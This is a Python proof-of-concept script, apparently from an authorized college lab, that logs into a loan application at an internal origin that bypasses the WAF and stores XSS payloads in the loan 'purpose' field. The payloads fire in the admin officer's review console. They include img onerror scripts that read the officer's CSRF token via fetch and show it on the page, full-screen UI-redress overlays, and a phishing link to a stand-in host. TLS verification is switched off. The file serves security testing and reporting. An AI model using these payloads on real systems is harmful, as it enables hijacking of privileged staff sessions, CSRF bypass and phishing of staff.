#!/usr/bin/env python3
"""FlexiCred s15 - authorized college lab (Task 5: Stored XSS).
Author / tester: Sarthi (account: sarthi.darji8) - self-registered, NOT the demo account.

Windows-friendly (pure stdlib - no requests/curl/pip needed).

Submits to the loan app at the INTERNAL origin so the edge nginx WAF is NOT in
the path. Each payload lands in `purpose` and renders in the admin officer review
console via React dangerouslySetInnerHTML (raw innerHTML) -> <img onerror> fires.

Design choice for the report: each PoC proves its impact by writing VISIBLE
evidence into the officer's own page (a banner / title change / on-page log) so
you can screenshot the effect in task5-ss/xss_sink_repro.html. It does NOT
exfiltrate other applicants' data to an external host - that is unnecessary to
demonstrate the finding and is out of scope for the lab.

Prereq: hosts file maps  s15.loan.flexicred.world -> 10.0.0.20
  (Windows: C:\\Windows\\System32\\drivers\\etc\\hosts , edit as Administrator)

Usage:
  python xss.py                 # store the default proof payload
  python xss.py <name>          # store one named payload (see --list)
  python xss.py --all           # store every payload (one application each)
  python xss.py --list          # print the payload menu, send nothing
  python xss.py --benign        # harmless sanity check (HTTP 200 baseline)
"""
import sys, json, ssl, urllib.request, http.cookiejar

SCHEME = "https"                 # if 443 doesn't answer internally, set "http"
HOST   = "s15.loan.flexicred.world"
USER   = "sarthi.darji8"
PASS   = "REDACTED_PASSWORD"
MARK   = "SARTHI-XSS"            # visible watermark so every PoC is attributable to me
BASE   = f"{SCHEME}://{HOST}"

# --- Payload menu ---------------------------------------------------------
# Distinct, report-worthy impact classes. Each carries the MARK watermark and
# makes its effect VISIBLE in the officer DOM (banner/title/log) so it can be
# screenshotted. No cross-user data is sent anywhere.
def payloads():
    return {
        # 1) Baseline: proves JS executes in the officer DOM and the WAF is out of the path.
        "alert":
            f'<img src=x onerror="alert(\'{MARK} fired in \'+document.domain)">',

        # 2) Context readout: shows what origin/URL the script runs in (confidentiality context),
        #    printed on-page instead of exfiltrated.
        "context":
            '<img src=x onerror="'
            f"document.title='{MARK}';"
            "var b=document.createElement(\'div\');"
            "b.style=\'position:fixed;top:0;left:0;z-index:99999;background:#c00;color:#fff;padding:6px;font:14px monospace\';"
            f"b.textContent='{MARK} executing as officer @ '+document.domain+' '+location.pathname;"
            "document.body.appendChild(b)"
            '">',

        # 3) CSRF-token exposure: /api/auth/me returns the anti-CSRF token in JS-readable JSON.
        #    Proves the token can be read in-session (defeats CSRF) WITHOUT sending it off-box -
        #    it is displayed on the page so you can screenshot that it was obtained.
        "csrf":
            '<img src=x onerror="'
            "fetch('/api/auth/me').then(r=>r.json()).then(function(d){"
            "var p=document.createElement(\'pre\');"
            f"p.textContent='{MARK} read officer CSRF token: '+d.csrfToken;"
            "p.style=\'background:#111;color:#0f0;padding:8px;font:13px monospace\';"
            "document.body.appendChild(p)})"
            '">',

        # 4) Defacement / phishing in the trusted admin UI (markup-only, no JS needed).
        #    Renders a fake 'officer verification' link inside the console.
        "phish":
            f'<h2>{MARK}: Action required by compliance</h2>'
            '<a href="//sarthi-lab.example/verify">Open secure officer verification portal</a>',

        # 5) UI redress: proves the attacker controls layout - overlays a banner over the review
        #    content, showing the officer's view can be manipulated/hidden.
        "overlay":
            '<img src=x onerror="'
            "var o=document.createElement(\'div\');"
            "o.style=\'position:fixed;inset:0;z-index:99998;background:#004;color:#fff;font:20px sans-serif;padding:40px\';"
            f"o.textContent='{MARK}: this officer review screen is attacker-controlled';"
            "document.body.appendChild(o)"
            '">',
    }

# --- argument handling ----------------------------------------------------
PL = payloads()
arg = sys.argv[1] if len(sys.argv) > 1 else "alert"

if arg == "--list":
    print(f"# {MARK} payload menu (tester: Sarthi / {USER})")
    for name, p in PL.items():
        print(f"\n[{name}]\n  {p}")
    sys.exit(0)

if arg == "--benign":
    jobs = [("benign", "BENIGN-sanity-check-by-Sarthi")]
elif arg == "--all":
    jobs = list(PL.items())
elif arg in PL:
    jobs = [(arg, PL[arg])]
else:
    print(f"unknown payload '{arg}'. run: python xss.py --list")
    sys.exit(1)

# --- HTTP plumbing: cookie jar + no-verify TLS + opener -------------------
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(
    urllib.request.HTTPSHandler(context=ctx),
    urllib.request.HTTPCookieProcessor(cj),
)

def req(path, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    r = urllib.request.Request(BASE + path, data=data, method="POST" if data else "GET")
    r.add_header("content-type", "application/json")
    for k, v in (headers or {}).items():
        r.add_header(k, v)
    try:
        resp = opener.open(r, timeout=25)
        return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

print(f"=== Task 5 Stored XSS PoC - tester: Sarthi ({USER}) ===")
print(f"target: {BASE}  (internal origin, edge WAF not in path)\n")

# --- Step 1: login, capture session cookie + CSRF token -------------------
code, body = req("/api/auth/login", {"username": USER, "password": PASS, "admin": False})
try:
    csrf = json.loads(body).get("csrfToken")
except Exception:
    csrf = None
print(f"login HTTP {code}  csrf={csrf}\n")

# --- Step 2: store each selected payload ----------------------------------
stored = []
for name, purpose in jobs:
    app = {
        "type": "Personal", "amount": 50000, "tenureMonths": 12,
        "repaymentFrequency": "Monthly", "repaymentMethod": "Net Banking", "repaymentAccount": "demo",
        "purpose": purpose,
        "confirmAccuracy": True, "acceptTerms": True, "consentProcessing": True, "noGuarantee": True,
    }
    code, body = req("/api/applications", app, {"x-csrf-token": csrf})
    ref = ""
    try:
        ref = json.loads(body).get("reference", "")
    except Exception:
        pass
    print(f"[{name:8}] submit HTTP {code}  ref={ref}  (200 == stored, no WAF)")
    stored.append(name)

# --- Step 3: verify verbatim round-trip (markup intact == unsanitized) ----
print("\n--- verify (last 8 of my applications) ---")
code, body = req("/api/applications")
try:
    for a in json.loads(body)[-8:]:
        print("  ", a.get("reference"), "=>", repr(a.get("purpose")))
except Exception:
    print("  verify HTTP", code, body[:200])

print(f"\nDone. Stored {len(stored)} payload(s) as Sarthi: {', '.join(stored)}")
print("Each fires when a loan officer opens the application in the admin review console.")
